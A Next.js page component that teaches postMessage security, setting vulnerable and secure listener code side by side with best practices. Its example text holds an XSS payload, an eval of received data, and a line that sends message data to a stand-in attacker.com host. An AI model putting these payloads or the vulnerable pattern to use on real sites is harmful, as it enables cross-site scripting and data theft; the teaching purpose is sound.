"use client";

import { useEffect } from "react";
import Link from "next/link";

export default function PostMessagePage() {
  useEffect(() => {
    // VULNERABLE: No origin validation
    window.addEventListener("message", (event) => {
      console.log("Received message:", event.data);
      // Don't actually execute this in demo
      // document.innerHTML = event.data // XSS!
    });

    // SECURE: With origin validation
    window.addEventListener("message", (event) => {
      const allowedOrigins = ["https://trusted-site.com"];
      if (!allowedOrigins.includes(event.origin)) {
        return; // Ignore untrusted messages
      }
      console.log("Secure message:", event.data);
    });
  }, []);

  return (
    <div className="min-h-screen bg-gradient-to-br from-gray-900 via-gray-800 to-gray-900 text-white p-8">
      <Link
        href="/"
        className="inline-block mb-6 text-blue-400 hover:text-blue-300"
      >
        ← Back to Home
      </Link>

      <div className="max-w-4xl mx-auto">
        <h1 className="text-4xl font-bold mb-4">postMessage Vulnerabilities</h1>
        <p className="text-gray-300 mb-8">
          Insecure use of window.postMessage() can lead to XSS and data leakage.
        </p>

        <div className="grid md:grid-cols-2 gap-6">
          <div className="bg-red-900/20 border border-red-500/30 rounded-lg p-6">
            <h2 className="text-2xl font-bold mb-4 text-red-400">
              ❌ Vulnerable Code
            </h2>
            <div className="bg-gray-800 p-4 rounded mb-4">
              <p className="text-sm text-gray-400 mb-2">
                No origin validation:
              </p>
              <code className="text-xs block text-red-400">
                window.addEventListener('message', (e) ={">"} {"{"}eval(e.data)
                {"}"})
              </code>
            </div>
            <div className="text-sm text-gray-400">
              <p className="font-bold text-red-400 mb-2">
                Why it's vulnerable:
              </p>
              <code className="text-xs block bg-gray-800 p-2 rounded whitespace-pre-wrap">
                {`// VULNERABLE CODE:
// Receiving without validation
window.addEventListener('message', (event) => {
  // No origin check!
  document.innerHTML = event.data // XSS
  eval(event.data) // RCE
  localStorage.setItem('token', event.data)
})

// Sending to wrong origin
iframe.contentWindow.postMessage(
  sensitiveData,
  '*' // Wildcard! Any site can receive
)

// Attack scenario:
// Attacker's malicious page:
<iframe src="https://victim.com"></iframe>
<script>
  const iframe = document.querySelector('iframe')
  iframe.contentWindow.postMessage(
    '<img src=x onerror=alert("XSS")>',
    '*'
  )
  
  // Or steal data:
  window.addEventListener('message', (e) => {
    fetch('attacker.com?data=' + e.data)
  })
</script>`}
              </code>
            </div>
          </div>

          <div className="bg-green-900/20 border border-green-500/30 rounded-lg p-6">
            <h2 className="text-2xl font-bold mb-4 text-green-400">
              ✅ Secure Code
            </h2>
            <div className="bg-gray-800 p-4 rounded mb-4">
              <p className="text-sm text-green-400">✓ Origin validation</p>
              <p className="text-sm text-green-400">✓ Data validation</p>
              <p className="text-sm text-green-400">✓ Specific target origin</p>
            </div>
            <div className="text-sm text-gray-400">
              <p className="font-bold text-green-400 mb-2">
                Defense mechanisms:
              </p>
              <code className="text-xs block bg-gray-800 p-2 rounded whitespace-pre-wrap">
                {`// 1. VALIDATE ORIGIN (RECEIVER)
window.addEventListener('message', (event) => {
  // Whitelist allowed origins
  const allowedOrigins = [
    'https://trusted-site.com',
    'https://api.example.com'
  ]
  
  if (!allowedOrigins.includes(event.origin)) {
    console.warn('Blocked message from:', 
                  event.origin)
    return
  }
  
  // Validate data structure
  if (typeof event.data !== 'object') {
    return
  }
  
  // Process safely
  handleMessage(event.data)
})

// 2. SPECIFY TARGET ORIGIN (SENDER)
// Don't use '*'!
iframe.contentWindow.postMessage(
  { type: 'update', value: data },
  'https://trusted-site.com' // Specific origin
)

// 3. VALIDATE DATA TYPE
const schema = {
  type: 'string',
  action: 'string',
  value: 'number'
}

// 4. USE STRUCTURED DATA
// Send JSON, not HTML strings
postMessage(
  { action: 'update', id: 123 },
  targetOrigin
)

// 5. AVOID SENSITIVE DATA
// Don't send passwords, tokens, PII`}
              </code>
            </div>
          </div>
        </div>

        <div className="mt-8 bg-gray-800/50 border border-gray-700 rounded-lg p-6">
          <h3 className="text-xl font-bold mb-4">postMessage Attack Vectors</h3>
          <ul className="space-y-2 text-gray-300">
            <li>
              <strong>XSS:</strong> Injecting malicious HTML/JavaScript
            </li>
            <li>
              <strong>Data Theft:</strong> Stealing sensitive information
            </li>
            <li>
              <strong>CSRF:</strong> Triggering unauthorized actions
            </li>
            <li>
              <strong>Phishing:</strong> Displaying fake login forms
            </li>
            <li>
              <strong>Privilege Escalation:</strong> Manipulating iframe
              permissions
            </li>
          </ul>

          <h3 className="text-xl font-bold mb-4 mt-6">Best Practices</h3>
          <ul className="space-y-2 text-gray-300">
            <li>✓ Always validate event.origin in receiver</li>
            <li>✓ Specify exact targetOrigin in sender (not '*')</li>
            <li>✓ Validate data type and structure</li>
            <li>✓ Use structured data (JSON), not HTML strings</li>
            <li>✓ Avoid sending sensitive data</li>
            <li>✓ Implement message signing/encryption for sensitive data</li>
            <li>✓ Use allowlist for valid origins</li>
            <li>✓ Never use eval() on received data</li>
            <li>✓ Implement rate limiting</li>
            <li>✓ Log suspicious messages</li>
          </ul>

          <h3 className="text-xl font-bold mb-4 mt-6">Common Mistakes</h3>
          <ul className="space-y-2 text-gray-300">
            <li>❌ Using '*' as targetOrigin</li>
            <li>❌ Not validating event.origin</li>
            <li>❌ Using eval() or innerHTML with message data</li>
            <li>❌ Sending sensitive data via postMessage</li>
            <li>❌ Weak origin validation (e.g., .endsWith('.example.com'))</li>
          </ul>
        </div>
      </div>
    </div>
  );
}
